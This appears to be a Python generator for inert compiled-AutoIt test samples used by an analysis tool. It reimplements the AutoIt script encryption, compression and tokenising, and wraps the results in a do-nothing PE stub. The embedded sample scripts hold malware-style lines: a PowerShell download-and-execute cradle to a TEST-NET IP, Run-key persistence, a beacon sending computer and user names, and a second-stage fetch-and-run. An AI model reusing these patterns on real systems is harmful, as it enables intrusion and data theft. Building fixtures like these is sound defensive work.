#!/usr/bin/env python3
# ════════════════════════════════════════════════════════════════════════════
# scripts/misc/generate_autoit_examples.py — the inert compiled-AutoIt examples.
#
# A program compiled by Aut2Exe is the AutoIt interpreter (about a megabyte)
# with the script added: as an RCDATA resource named SCRIPT (AutoIt 3.3.10
# and later) or appended after the image (earlier). These examples are the
# same format at a few kilobytes: a stand-in stub that does nothing (its
# entry point is `xor eax, eax; ret`) carrying the strings an AutoIt stub
# has, and the script data laid out, tokenised, compressed and encrypted as
# Aut2Exe writes it (the layout is described in
# src/renderers/autoit-script.js). Nothing here runs: the stub cannot run a
# script, and the hosts named are `.invalid` names and TEST-NET addresses.
#
#     python3 scripts/misc/generate_autoit_examples.py
#
# The outputs are byte-identical on every run (fixed times and keys).
#
# Outputs:
#   examples/pe/autoit-dropper.exe   EA06 (AutoIt 3.2.6+) in the SCRIPT
#       resource: a tokenised script that installs and runs a batch file it
#       carries (FileInstall), sets a Run key, posts to a gate, and keeps a
#       PowerShell download cradle as BinaryToString("0x…"); two carried
#       files; the "no command-line execution" option.
#   examples/pe/autoit-legacy.exe    EA05 (AutoIt 3.2.0 – 3.2.5) appended to
#       the stub: the script as source text, a carried VBScript.
#   examples/autoit/launcher.a3x     a bare EA06 script (.a3x): downloads a
#       second script and runs it with /AutoIt3ExecuteScript.
# ════════════════════════════════════════════════════════════════════════════

from __future__ import annotations

import hashlib
import re
import struct
import sys
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent.parent
M32 = 0xFFFFFFFF
SIG = bytes.fromhex('a3484bbe986c4aa9994c530a86d6487d')

# ─── Keystreams ──────────────────────────────────────────────────────────────


def _rol(x: int, n: int) -> int:
    return ((x << n) | (x >> (32 - n))) & M32


def lame(seed: int):
    """EA06: a lagged additive generator; a byte is the top byte of every
    second output."""
    g = []
    s = seed & M32
    for _ in range(17):
        s = (1 - s * 0x53A9B4FB) & M32
        g.append(s)
    st = {'c0': 0, 'c1': 10}

    def step():
        c0, c1 = st['c0'], st['c1']
        x = (_rol(g[c0], 9) + _rol(g[c1], 13)) & M32
        g[c0] = x
        st['c0'] = 16 if c0 == 0 else c0 - 1
        st['c1'] = 16 if c1 == 0 else c1 - 1
        return x
    for _ in range(9):
        step()

    def nxt():
        step()
        return step() >> 24
    return nxt


def mt(seed: int):
    """EA05: MT19937; a byte is the low byte of the output shifted right by one."""
    s = [0] * 624
    s[0] = seed & M32
    for i in range(1, 624):
        s[i] = (0x6C078965 * (s[i - 1] ^ (s[i - 1] >> 30)) + i) & M32
    st = {'i': 624}

    def nxt():
        if st['i'] >= 624:
            for k in range(624):
                y = (s[k] & 0x80000000) | (s[(k + 1) % 624] & 0x7FFFFFFF)
                s[k] = s[(k + 397) % 624] ^ (y >> 1) ^ (0x9908B0DF if y & 1 else 0)
            st['i'] = 0
        y = s[st['i']]
        st['i'] += 1
        y ^= y >> 11
        y ^= (y << 7) & 0x9D2C5680
        y ^= (y << 15) & 0xEFC60000
        y ^= y >> 18
        return (y >> 1) & 0xFF
    return nxt


def crypt(data: bytes, seed: int, gen: str) -> bytes:
    nxt = lame(seed) if gen == 'EA06' else mt(seed)
    return bytes(b ^ nxt() for b in data)


def adler32(d: bytes) -> int:
    a, b = 1, 0
    for x in d:
        a = (a + x) % 65521
        b = (b + a) % 65521
    return (b << 16) | a


# ─── Compression (LZSS over a bit stream) ────────────────────────────────────

class Bits:
    def __init__(self):
        self.out = bytearray()
        self.acc = 0
        self.n = 0

    def put(self, v: int, k: int):
        for i in range(k - 1, -1, -1):
            self.acc = (self.acc << 1) | ((v >> i) & 1)
            self.n += 1
            if self.n == 8:
                self.out.append(self.acc)
                self.acc = self.n = 0

    def done(self) -> bytes:
        while self.n:
            self.put(0, 1)
        if len(self.out) % 2:
            self.out.append(0)
        return bytes(self.out)


def _put_len(bits: Bits, n: int):
    L = n - 3
    if L < 3:
        bits.put(L, 2)
        return
    bits.put(3, 2)
    if L - 3 < 7:
        bits.put(L - 3, 3)
        return
    bits.put(7, 3)
    if L - 10 < 31:
        bits.put(L - 10, 5)
        return
    bits.put(31, 5)
    if L - 41 < 255:
        bits.put(L - 41, 8)
        return
    bits.put(255, 8)
    r = L - 296
    while r >= 255:
        bits.put(255, 8)
        r -= 255
    bits.put(r, 8)


def compress(data: bytes, gen: str) -> bytes:
    """Greedy LZSS: a literal is flagged 1 in EA06 and 0 in EA05."""
    lit = 1 if gen == 'EA06' else 0
    bits = Bits()
    heads: dict[bytes, list[int]] = {}
    i = 0
    while i < len(data):
        best, dist = 0, 0
        key = data[i:i + 3]
        if len(key) == 3:
            for j in reversed(heads.get(key, [])[-64:]):
                if i - j > 0x7FFF:
                    break
                n = 0
                while i + n < len(data) and n < 4000 and data[j + n] == data[i + n]:
                    n += 1
                if n > best:
                    best, dist = n, i - j
        if best >= 3:
            bits.put(1 - lit, 1)
            bits.put(dist, 15)
            _put_len(bits, best)
            step = best
        else:
            bits.put(lit, 1)
            bits.put(data[i], 8)
            step = 1
        for k in range(i, i + step):
            if k + 3 <= len(data):
                heads.setdefault(data[k:k + 3], []).append(k)
        i += step
    return gen.encode() + struct.pack('>I', len(data)) + bits.done()


# ─── Tokenising (EA06) ───────────────────────────────────────────────────────

KEYWORDS = set('AND BYREF CASE CONST CONTINUECASE CONTINUELOOP DEFAULT DIM DO ELSE ELSEIF ENDFUNC ENDIF ENDSELECT '
               'ENDSWITCH ENDWITH ENUM EXIT EXITLOOP FALSE FOR FUNC GLOBAL IF IN LOCAL NEXT NOT NULL OR REDIM RETURN '
               'SELECT STATIC STEP SWITCH THEN TO TRUE UNTIL VOLATILE WEND WHILE WITH'.split())
BUILTINS = set('BINARYTOSTRING DLLCALL EXIT FILEEXISTS FILEINSTALL FILEDELETE INETGET OBJCREATE REGWRITE RUN SHELLEXECUTE '
               'SLEEP STRINGLEN STRINGREVERSE STRINGTOBINARY MSGBOX CHR CHRW EXECUTE'.split())
OPS = {',': 0x40, '=': 0x41, '>': 0x42, '<': 0x43, '<>': 0x44, '>=': 0x45, '<=': 0x46, '(': 0x47, ')': 0x48,
       '+': 0x49, '-': 0x4A, '/': 0x4B, '*': 0x4C, '&': 0x4D, '[': 0x4E, ']': 0x4F, '==': 0x50, '^': 0x51,
       '+=': 0x52, '-=': 0x53, '/=': 0x54, '*=': 0x55, '&=': 0x56, '?': 0x57, ':': 0x58}
LEX = re.compile(r'''\s*(?:(?P<str>"(?:[^"]|"")*"|'(?:[^']|'')*')|(?P<num>0x[0-9A-Fa-f]+|\d+\.\d+|\d+)
    |(?P<var>\$\w+)|(?P<mac>@\w+)|(?P<prop>\.\w+)|(?P<id>\w+)
    |(?P<op><>|>=|<=|==|\+=|-=|/=|\*=|&=|[-+*/&^=<>(),\[\]?:]))''', re.X)


def _name(op: int, s: str) -> bytes:
    n = len(s)
    units = s.encode('utf-16-le')
    return bytes([op]) + struct.pack('<I', n) + b''.join(
        struct.pack('<H', struct.unpack_from('<H', units, 2 * i)[0] ^ (n & 0xFFFF)) for i in range(n))


def _number(v) -> bytes:
    if isinstance(v, float):
        return b'\x20' + struct.pack('<d', v)
    if -2**31 <= v < 2**31:
        return b'\x05' + struct.pack('<i', v)
    return b'\x10' + struct.pack('<q', v)


def tokenise(src: str) -> bytes:
    """The subset of AutoIt the examples use, as Aut2Exe tokenises it:
    comments and blank lines dropped, names upper-cased, `- N` written as
    `+ -N`."""
    lines = []
    for raw in src.splitlines():
        s = raw.strip()
        if not s or s.startswith(';'):
            continue
        if s.startswith('#'):
            lines.append(_name(0x37, s) + b'\x7f')
            continue
        out = bytearray()
        toks = []
        p = 0
        while p < len(s):
            if s[p] == ';':
                break
            m = LEX.match(s, p)
            if not m or m.end() == p:
                raise ValueError('cannot tokenise: ' + s[p:])
            p = m.end()
            toks.append((m.lastgroup, m.group(m.lastgroup)))
        i = 0
        while i < len(toks):
            k, v = toks[i]
            if k == 'op' and v == '-' and i + 1 < len(toks) and toks[i + 1][0] == 'num':
                n = toks[i + 1][1]
                val = int(n, 16) if n.lower().startswith('0x') else float(n) if '.' in n else int(n)
                out += bytes([OPS['+']]) + _number(-val)
                i += 2
                continue
            if k == 'str':
                out += _name(0x36, v[1:-1].replace(v[0] * 2, v[0]))
            elif k == 'num':
                out += _number(int(v, 16) if v.lower().startswith('0x') else float(v) if '.' in v else int(v))
            elif k == 'var':
                out += _name(0x33, v[1:].upper())
            elif k == 'mac':
                out += _name(0x32, v[1:].upper())
            elif k == 'prop':
                out += _name(0x35, v[1:])
            elif k == 'op':
                out += bytes([OPS[v]])
            else:
                u = v.upper()
                if u in KEYWORDS:
                    out += _name(0x30, u)
                elif u in BUILTINS:
                    out += _name(0x31, u)
                else:
                    out += _name(0x34, u)
            i += 1
        lines.append(bytes(out) + b'\x7f')
    return struct.pack('<I', len(lines)) + b''.join(lines)


# ─── Entries and the script data ─────────────────────────────────────────────

GEN = {
    'EA06': dict(file=0x18EE, nameLen=0xADBC, name=0xB33F, pathLen=0xF820, path=0xF479, size=0x87BC, crc=0xA685, data=0x2477),
    'EA05': dict(file=0x16FA, nameLen=0x29BC, name=0xA25E, pathLen=0x29AC, path=0xF25E, size=0x45AA, crc=0xC3D2, data=0x22AF),
}


def filetime(iso_seconds: int) -> tuple[int, int]:
    ft = (iso_seconds + 11644473600) * 10_000_000
    return ft >> 32, ft & M32


def entry(gen: str, key_sum: int, name: str, path: str, data: bytes, when: int, compressed: bool = True) -> bytes:
    g = GEN[gen]
    wide = gen == 'EA06'
    enc = (lambda s: s.encode('utf-16-le')) if wide else (lambda s: s.encode('cp1252'))
    stored = compress(data, gen) if compressed and data else data
    out = crypt(b'FILE', g['file'], gen)
    out += struct.pack('<I', len(name) ^ g['nameLen']) + crypt(enc(name), g['name'] + len(name), gen)
    out += struct.pack('<I', len(path) ^ g['pathLen']) + crypt(enc(path), g['path'] + len(path), gen)
    out += bytes([1 if compressed and data else 0])
    out += struct.pack('<III', len(stored) ^ g['size'], len(data) ^ g['size'], adler32(stored) ^ g['crc'])
    hi, lo = filetime(when)
    out += struct.pack('<IIII', hi, lo, hi, lo)
    out += crypt(stored, (g['data'] + key_sum) & M32, gen)
    return out


def script_data(gen: str, key: bytes, entries: list[bytes]) -> bytes:
    return SIG + b'AU3!' + gen.encode() + key + b''.join(entries) + b'AU3!' + gen.encode()


# ─── The stand-in stub ───────────────────────────────────────────────────────

STUB_STRINGS = (b'This is a third-party compiled AutoIt script.\0'
                + 'Software\\AutoIt v3\\AutoIt\0AutoIt v3 GUI\0'.encode('utf-16-le')
                + b'stand-in stub for an inert example: it runs nothing\0')


def pe_stub(rsrc: bytes | None = None) -> bytes:
    """A PE32 GUI program whose entry point returns 0, with the strings an
    AutoIt stub has in .rdata and, when given, an RCDATA resource SCRIPT."""
    fa, sa = 0x200, 0x1000
    rsrc_rva = 3 * sa
    rsrc_dir = _resources(rsrc, rsrc_rva) if rsrc is not None else b''
    nsec = 3 if rsrc is not None else 2
    dos = bytearray(64)
    dos[0:2] = b'MZ'
    struct.pack_into('<I', dos, 0x3C, 0x40)
    coff = struct.pack('<HHIIIHH', 0x14C, nsec, 0, 0, 0, 0xE0, 0x0102)
    rsz = (len(rsrc_dir) + fa - 1) // fa * fa
    image = rsrc_rva + ((len(rsrc_dir) + sa - 1) // sa * sa if rsrc is not None else 0)
    opt = bytearray(0xE0)
    struct.pack_into('<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII', opt, 0,
                     0x10B, 14, 0, fa, fa + rsz, 0, sa, sa, 2 * sa, 0x400000, sa, fa,
                     6, 0, 0, 0, 6, 0, 0, max(image, 3 * sa), fa, 0, 2, 0x8140,
                     0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    if rsrc is not None:
        struct.pack_into('<II', opt, 96 + 2 * 8, rsrc_rva, len(rsrc_dir))    # data directory 2: resources
    text = b'\x31\xc0\xc3'.ljust(fa, b'\0')
    rdata = STUB_STRINGS.ljust((len(STUB_STRINGS) + fa - 1) // fa * fa, b'\0')
    sec = struct.pack('<8sIIIIIIHHI', b'.text', 3, sa, fa, fa, 0, 0, 0, 0, 0x60000020)
    sec += struct.pack('<8sIIIIIIHHI', b'.rdata', len(STUB_STRINGS), 2 * sa, len(rdata), 2 * fa, 0, 0, 0, 0, 0x40000040)
    if rsrc is not None:
        sec += struct.pack('<8sIIIIIIHHI', b'.rsrc', len(rsrc_dir), rsrc_rva, rsz, 2 * fa + len(rdata), 0, 0, 0, 0, 0x40000040)
    hdr = bytes(dos) + b'PE\0\0' + coff + bytes(opt) + sec
    out = hdr.ljust(fa, b'\0') + text + rdata
    if rsrc is not None:
        out += rsrc_dir.ljust(rsz, b'\0')
    return out


def _resources(data: bytes, rva: int) -> bytes:
    """A resource directory with one leaf: RCDATA / "SCRIPT" / 2057."""
    d = lambda named, ids: struct.pack('<IIHHHH', 0, 0, 0, 0, named, ids)     # noqa: E731
    root = d(0, 1) + struct.pack('<II', 10, 0x80000000 | 24)                  # type 10 → +24
    typ = d(1, 0) + struct.pack('<II', 0x80000000 | 72, 0x80000000 | 48)       # "SCRIPT" (+72) → +48
    nam = d(0, 1) + struct.pack('<II', 2057, 88)                              # language → data entry +88
    name = struct.pack('<H', 6) + 'SCRIPT'.encode('utf-16-le')               # 14 bytes at +72
    head = root + typ + nam + name                                            # 86 bytes
    head = head.ljust(88, b'\0')
    data_off = 88 + 16
    leaf = struct.pack('<IIII', rva + data_off, len(data), 0, 0)
    return head + leaf + data


# ─── The examples ────────────────────────────────────────────────────────────

T0 = 1_700_000_000          # 2023-11-14T22:13:20Z
TMP = 'C:\\Users\\builder\\AppData\\Local\\AutoIt v3\\Aut2Exe\\'


def _hex_text(s: str) -> str:
    return '0x' + s.encode('utf-8').hex().upper()


DROPPER = '''#NoTrayIcon
#RequireAdmin
; Inert example: the hosts are .invalid names and TEST-NET addresses.
Global Const $sGate = "http://update-check.example.invalid/gate.php"
Global $sDrop = @TempDir & "\\svc-helper.bat"
Global $sCmd = BinaryToString("%s")
FileInstall(".\\payload\\svc-helper.bat", $sDrop, 1)
FileInstall(".\\payload\\readme.txt", @TempDir & "\\readme.txt", 1)
Func _Beacon($sUrl)
	Local $oHttp = ObjCreate("WinHttp.WinHttpRequest.5.1")
	$oHttp.Open("POST", $sUrl, False)
	$oHttp.Send("id=" & @ComputerName & "&user=" & @UserName)
	Return $oHttp.ResponseText
EndFunc
Func _Persist()
	RegWrite("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "SvcHelper", "REG_SZ", $sDrop)
EndFunc
If Not FileExists($sDrop) Then Exit -1
_Persist()
Local $sReply = _Beacon($sGate)
If StringLen($sReply) > 0 Then Run(@ComSpec & " /c " & $sCmd, "", @SW_HIDE)
Local $iWait = 10 - 3
Sleep($iWait * 1000)
''' % _hex_text("powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')")

HELPER_BAT = (b'@echo off\r\nrem inert example: never run\r\n'
              b'reg add "HKCU\\Software\\Example" /v Beacon /d "http://198.51.100.24/ping" /f\r\n')
README = b'Inert example file carried by an AutoIt script (FileInstall).\r\n'

LEGACY = '''; Inert example (AutoIt 3.2.4 era, source text)
$url = "http://legacy.example.invalid/update.txt"
InetGet($url, @TempDir & "\\update.txt")
FileInstall("C:\\build\\tools\\helper.vbs", @TempDir & "\\helper.vbs")
Run("wscript.exe " & @TempDir & "\\helper.vbs")
'''
HELPER_VBS = b'\' inert example\r\nWScript.Echo "http://legacy.example.invalid/next"\r\n'

LAUNCHER = '''#NoTrayIcon
; Inert example: fetches a second script and runs it with the interpreter.
Local $sUrl = "https://cdn.example.invalid/stage2.a3x"
InetGet($sUrl, @AppDataDir & "\\stage2.a3x", 1)
ShellExecute(@AutoItExe, '/AutoIt3ExecuteScript "' & @AppDataDir & '\\stage2.a3x"')
'''


def ea06_data(script: str, files: list[tuple[str, str, bytes]], tmp: str) -> bytes:
    key = hashlib.md5(b'inert example ' + tmp.encode()).digest()
    ents = [entry('EA06', 0, '>>>AUTOIT NO CMDEXECUTE<<<', TMP + tmp + '.tmp', b'', T0, compressed=False),
            entry('EA06', 0, '>>>AUTOIT SCRIPT<<<', TMP + tmp + '.tmp.tok', tokenise(script), T0)]
    for name, path, data in files:
        ents.append(entry('EA06', 0, name, path, data, T0 - 86400))
    return script_data('EA06', key, ents)


def dropper_exe() -> bytes:
    data = ea06_data(DROPPER, [
        ('.\\payload\\svc-helper.bat', 'C:\\Users\\builder\\project\\payload\\svc-helper.bat', HELPER_BAT),
        ('.\\payload\\readme.txt', 'C:\\Users\\builder\\project\\payload\\readme.txt', README),
    ], 'aut1A2B')
    return pe_stub(data)


def legacy_exe() -> bytes:
    key = hashlib.md5(b'inert example password').digest()
    s = sum(key)
    ents = [entry('EA05', s, '>AUTOIT SCRIPT<', 'C:\\build\\legacy.au3', LEGACY.replace('\n', '\r\n').encode('cp1252'), T0 - 5 * 365 * 86400),
            entry('EA05', s, 'C:\\build\\tools\\helper.vbs', 'C:\\build\\tools\\helper.vbs', HELPER_VBS, T0 - 5 * 365 * 86400)]
    return pe_stub() + script_data('EA05', key, ents)


def launcher_a3x() -> bytes:
    return ea06_data(LAUNCHER, [], 'aut3C4D')


def main() -> int:
    outs = {
        'examples/pe/autoit-dropper.exe': dropper_exe(),
        'examples/pe/autoit-legacy.exe': legacy_exe(),
        'examples/autoit/launcher.a3x': launcher_a3x(),
    }
    for rel, data in outs.items():
        p = REPO / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
        print('wrote %s (%d bytes)' % (rel, len(data)))
    return 0


if __name__ == '__main__':
    sys.exit(main())
